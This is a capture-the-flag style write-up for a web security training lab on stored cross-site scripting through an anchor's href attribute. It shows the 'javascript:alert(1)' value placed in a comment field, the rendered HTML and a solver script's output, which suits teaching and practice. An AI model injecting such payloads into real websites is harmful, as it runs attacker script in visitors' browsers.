# Lab: Stored XSS into anchor href attribute with double quotes HTML-encoded

### Instructions

This lab contains a stored cross-site scripting vulnerability in the comment functionality. To solve this lab, submit a comment that calls the `alert` function when the comment author name is clicked. 

### Solution

Making a post on a comment and including the website `http://test.com` we see our comment in an `href`:

```html
 <a id="author" href="http://test.com">test</a> | 18 December 2026
```

Let's post another comment, and this time in the email field enter:

```js
javascript:alert(1)
```

Our comment now looks like:

```html
<a id="author" href="javascript:alert(1)">test</a> | 18 December 2026
```

Which marks the lab as solved.

### Python Solution

See `xss_08.py`.

```
┌──(ryan㉿kali)-[~/PortSwigger_Labs/Cross-Site_Scripting/XSS_08_stored_xss_into_anchor_href_attribute_with_double_quotes_html-encoded]
└─$ python xss_08.py https://0a520090042615fa8207244400630099.web-security-academy.net/
[*] Performing stored XSS to trigger an alert
[+] Payload is: javascript:alert(1)
[+] Lab solved!
```